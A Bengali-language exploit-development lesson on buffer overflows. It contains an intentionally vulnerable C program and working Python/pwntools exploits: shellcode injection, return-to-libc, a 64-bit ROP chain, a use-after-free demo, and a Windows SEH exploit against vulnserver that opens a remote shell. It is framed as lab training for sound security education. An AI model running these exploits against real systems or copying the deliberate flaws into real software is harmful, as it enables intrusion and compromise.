# ক্লাস ০১: Buffer Overflow Mastery — Stack, Heap ও SEH Exploitation 💣

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** C, Assembly basics, GDB, v1/v2 সম্পন্ন

---

## 🎯 এই ক্লাসে যা শিখবেন

- Stack-based Buffer Overflow (32-bit ও 64-bit)
- Heap Overflow মেকানিজম
- SEH (Structured Exception Handler) Overflow — Windows
- ASLR, DEP/NX, Stack Canaries বাইপাস টেকনিক
- Real CVE exploit analysis

---

## ১. মেমোরি ল্যাআউট রিভিউ (গভীরভাবে)

```
Process Memory Layout:
┌─────────────────────┐  High Address
│    Stack            │  ↓ grows down
│    (local vars,     │
│     return addr)    │
├─────────────────────┤
│    Heap             │  ↑ grows up
│    (malloc/new)     │
├─────────────────────┤
│    BSS Segment      │  Uninit globals
├─────────────────────┤
│    Data Segment     │  Init globals
├─────────────────────┤
│    Text Segment     │  Executable code
└─────────────────────┘  Low Address (0x0)
```

### Stack Frame বিস্তারিত

```asm
; function call এ stack কিভাবে কাজ করে:
; calling convention: cdecl (32-bit)

push arg2          ; arguments push হয় right-to-left
push arg1
call function      ; return address push + jump
; ── inside function ──
push ebp           ; old base pointer save
mov ebp, esp       ; new base pointer set
sub esp, 0x40      ; local variables এর জায়গা
; ... function body ...
leave              ; mov esp, ebp; pop ebp
ret                ; return address pop → jump
```

---

## ২. Stack-Based Buffer Overflow (32-bit)

### ভালনারেবল কোড বিশ্লেষণ

```c
// vuln.c — ক্লাসিক স্ট্যাক ওভারফ্লো
#include <stdio.h>
#include <string.h>

void secret() {
    printf("[*] আপনি secret function-এ পৌঁছেছেন! Shell পাচ্ছেন...\n");
    system("/bin/bash");
}

void vulnerable(char *input) {
    char buffer[64];          // মাত্র 64 bytes
    strcpy(buffer, input);    // ❌ কোনো bounds check নেই!
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        printf("Usage: %s <input>\n", argv[0]);
        return 1;
    }
    vulnerable(argv[1]);
    return 0;
}
```

### Compile ও Exploit করা

```bash
# Compile (protections বন্ধ করে — lab purposes)
gcc -m32 -fno-stack-protector -z execstack -no-pie -o vuln vuln.c

# GDB দিয়ে বিশ্লেষণ
gdb -q ./vuln

(gdb) disas vulnerable
(gdb) break *vulnerable+32
(gdb) run $(python3 -c "print('A'*80)")

# EIP কোথায় overwrite হয় খুঁজুন
(gdb) info registers eip
```

### Exploit Script (Python)

```python
#!/usr/bin/env python3
# exploit_stack.py

import struct
import subprocess

# Step 1: Offset খুঁজুন
# pattern তৈরি করুন → crash → EIP তে pattern দেখুন → offset calculate

OFFSET = 76  # buffer(64) + saved_ebp(4) + alignment = 76 bytes padding

# Step 2: secret() function address খুঁজুন
# gdb: print &secret → 0x080491a6
SECRET_ADDR = struct.pack("<I", 0x080491a6)  # little-endian

# Step 3: Payload তৈরি
payload = b"A" * OFFSET + SECRET_ADDR

subprocess.run(["./vuln", payload])
```

### Cyclic Pattern দিয়ে Offset বের করা

```bash
# pwntools দিয়ে pattern তৈরি
python3 -c "from pwn import *; print(cyclic(200).decode())" > pattern.txt

# GDB তে crash দেখুন
gdb -q ./vuln
(gdb) run $(cat pattern.txt)
# EIP: 0x61616175 → cyclic_find(0x61616175) = 76
python3 -c "from pwn import *; print(cyclic_find(0x61616175))"
```

---

## ৩. Shellcode Injection

```python
#!/usr/bin/env python3
from pwn import *

# x86 Linux /bin/sh shellcode (25 bytes)
SHELLCODE = (
    b"\x31\xc0"          # xor eax, eax
    b"\x50"              # push eax
    b"\x68\x2f\x2f\x73\x68"  # push "//sh"
    b"\x68\x2f\x62\x69\x6e"  # push "/bin"
    b"\x89\xe3"          # mov ebx, esp
    b"\x89\xc1"          # mov ecx, eax
    b"\x89\xc2"          # mov edx, eax
    b"\xb0\x0b"          # mov al, 11 (execve syscall)
    b"\xcd\x80"          # int 0x80
)

OFFSET = 76
NOP_SLED = b"\x90" * 16  # NOPs slide

# Stack address থেকে buffer address estimate করুন
# gdb: x/40wx $esp — buffer শুরু খুঁজুন
BUFFER_ADDR = struct.pack("<I", 0xffffd4a0)  # stack address

payload = NOP_SLED + SHELLCODE + b"A" * (OFFSET - len(NOP_SLED) - len(SHELLCODE)) + BUFFER_ADDR

with open("payload.bin", "wb") as f:
    f.write(payload)

print(f"[*] Payload size: {len(payload)} bytes")
print(f"[*] Run: ./vuln $(cat payload.bin)")
```

---

## ৪. Modern Protections ও Bypass

### ASLR (Address Space Layout Randomization)

```bash
# ASLR চেক করুন
cat /proc/sys/kernel/randomize_va_space
# 0 = disabled, 1 = partial, 2 = full

# ASLR বাইপাস টেকনিক:
# ১. Information Leak — format string দিয়ে stack address ফাঁস
# ২. Brute Force — 32-bit এ মাত্র 2^16 address space
# ৩. Return-to-PLT — .plt section ASLR-immunity থেকে ব্যবহার
# ৪. Heap Spray — আন্দাজ করে বড় area fill করা

# Format String দিয়ে leak:
# printf(user_input) → %p দিয়ে stack pointers লিক করুন
```

### Stack Canary Bypass

```c
// Canary কিভাবে কাজ করে:
// Function শুরুতে: canary = random_value
// Function শেষে: if (canary != original) → abort!

// Bypass পদ্ধতি:
// ১. Format String দিয়ে canary value লিক করুন
// ২. Brute force (forking programs এ)
// ৩. Overwrit canary with correct value (যদি লিক হয়)
```

### DEP/NX Bypass — Return-to-libc

```python
#!/usr/bin/env python3
# NX bypass: shellcode inject করা যাবে না, তাই libc function call করি

from pwn import *

# libc address খুঁজুন:
# gdb: info proc mappings → libc base
# ldd ./vuln → libc শুরুর address
# readelf -s /lib/i386-linux-gnu/libc.so.6 | grep " system"

LIBC_BASE  = 0xf7d60000   # ldd আউটপুট থেকে
SYSTEM_OFF = 0x0003cd10   # readelf থেকে
BINSH_OFF  = 0x001b75aa   # strings -a -t x libc.so | grep /bin/sh

SYSTEM = LIBC_BASE + SYSTEM_OFF
BINSH  = LIBC_BASE + BINSH_OFF

OFFSET = 76

# Stack layout: [padding] [system()] [fake_ret] ["/bin/sh"]
payload = (
    b"A" * OFFSET +
    p32(SYSTEM) +       # EIP → system()
    p32(0xdeadbeef) +   # fake return address (system এর পর)
    p32(BINSH)          # system() এর argument
)

p = process(["./vuln", payload])
p.interactive()
```

---

## ৫. SEH (Structured Exception Handler) Overflow — Windows

```python
#!/usr/bin/env python3
# Windows SEH Overflow — vulnserver.exe এর TRUN command
from pwn import *

# SEH Overflow কিভাবে কাজ করে:
# 1. Exception handler chain overwrite করুন
# 2. next SEH + SEH handler দুটো overwrite হয়
# 3. SEH handler → POP POP RET gadget এ point করুন
# 4. POP POP RET → next SEH execute করে (shellcode এর দিকে jump)

TARGET = "192.168.1.100"
PORT = 9999

OFFSET_TO_NSEH = 2003
NSEH = b"\xeb\x06\x90\x90"  # JMP SHORT 6 (shellcode এ লাফ)

# !mona modules → SafeSEH, ASLR, NXCompat সব False যে module খুঁজুন
# !mona seh -m essfunc.dll → POP POP RET এর address
POP_POP_RET = b"\xb4\x10\x50\x62"  # essfunc.dll: 0x6250b4

# msfvenom shellcode (badchars বাদ দিয়ে)
SHELLCODE = (
    b"\xdb\xc0\xd9\x74\x24\xf4\x5e\x31\xc9\xb1\x52"
    # ... (truncated — real exploit এ full shellcode হবে)
)
NOP_SLED = b"\x90" * 16

payload = b"TRUN /.:/"
payload += b"A" * OFFSET_TO_NSEH
payload += NSEH
payload += POP_POP_RET
payload += NOP_SLED
payload += SHELLCODE

s = remote(TARGET, PORT)
s.send(payload)
s.interactive()
```

---

## ৬. 64-bit Stack Overflow পার্থক্য

```python
# 64-bit calling convention ভিন্ন!
# Arguments: rdi, rsi, rdx, rcx, r8, r9, then stack
# Return address: 8 bytes (not 4)
# RSP must be 16-byte aligned before call

from pwn import *

elf = ELF("./vuln64")
rop = ROP(elf)

# Target: call system("/bin/sh")
# rdi = pointer to "/bin/sh"  (1st argument)

BIN_SH = next(elf.search(b"/bin/sh\x00"))

rop.call(elf.symbols["system"], [BIN_SH])

OFFSET = 88  # 64-bit এ সাধারণত বড়
payload = b"A" * OFFSET + rop.chain()

p = process("./vuln64")
p.send(payload)
p.interactive()
```

---

## ৭. Heap Exploitation ভূমিকা

```c
// Use-After-Free (UAF) — সহজ উদাহরণ
#include <stdlib.h>
#include <string.h>

typedef struct {
    void (*func)();
    char data[24];
} Object;

void evil() { system("/bin/sh"); }
void normal() { puts("Normal function"); }

int main() {
    Object *obj = malloc(sizeof(Object));
    obj->func = normal;

    free(obj);  // ← memory free হলো

    // ❌ কিন্তু obj pointer এখনো ব্যবহার হচ্ছে!
    // Heap Spray দিয়ে freed chunk এ evil() address বসান
    char *spray = malloc(sizeof(Object));
    *(void**)spray = evil;  // function pointer overwrite

    obj->func();  // ← triggers evil()!
}
```

---

## ৮. প্র্যাকটিক্যাল ল্যাব

### ল্যাব ১: Protostar Stack Challenges

```bash
# Protostar VM (exploit.education) ডাউনলোড করুন
# Target: stack0 → stack7

# Stack0: buffer overflow দিয়ে variable modify
python3 -c "print('A'*64 + '\x01'*4)" | ./stack0

# Stack4: EIP control + return to win()
python3 -c "
import struct
payload = b'A' * 76
payload += struct.pack('<I', 0x080483f4)  # win() address
print(payload.decode('latin-1'))
" | ./stack4
```

### ল্যাব ২: pwn.college (practice.pwn.college)

```bash
# https://pwn.college — বিনামূল্যে pwn challenge
# Module: Program Security → Memory Safety → Stack Exploitation
# প্রতিটি level একটু একটু কঠিন হয়
```

### ল্যাব ৩: HackTheBox Pwn Challenges

```bash
# দুর্দান্ত PWN challenges:
# - "You know 0xDiablos" — 32-bit ret2win
# - "bf" — brainfuck VM exploitation
# - "Space" — 64-bit ROP
```

---

## ৯. Debugging Workflow (Professional)

```bash
# GDB + PEDA (Python Exploit Development Assistance)
git clone https://github.com/longld/peda.git ~/peda
echo "source ~/peda/peda.py" >> ~/.gdbinit

# PEDA এর শক্তিশালী commands:
(gdb) checksec        # protection status
(gdb) pattern create 200   # cyclic pattern
(gdb) pattern offset $eip  # offset find
(gdb) ropgadget       # ROP gadget search
(gdb) dumpargs        # function arguments দেখুন

# pwndbg (আরেকটি excellent plugin)
git clone https://github.com/pwndbg/pwndbg
cd pwndbg && ./setup.sh
```

---

## ✅ চেকলিস্ট

- [ ] Stack memory layout সম্পূর্ণ বুঝি
- [ ] 32-bit stack overflow exploit লিখতে পারি
- [ ] Cyclic pattern দিয়ে offset বের করতে পারি
- [ ] Shellcode inject করতে পারি
- [ ] Return-to-libc দিয়ে NX বাইপাস করতে পারি
- [ ] SEH overflow মেকানিজম বুঝি
- [ ] 64-bit overflow এর calling convention বুঝি
- [ ] Protostar stack0-4 সম্পন্ন করেছি

---

[🏠 হোম](README.md) | [➡️ পরবর্তী: Class 02 — ROP Chains](class-02.md)
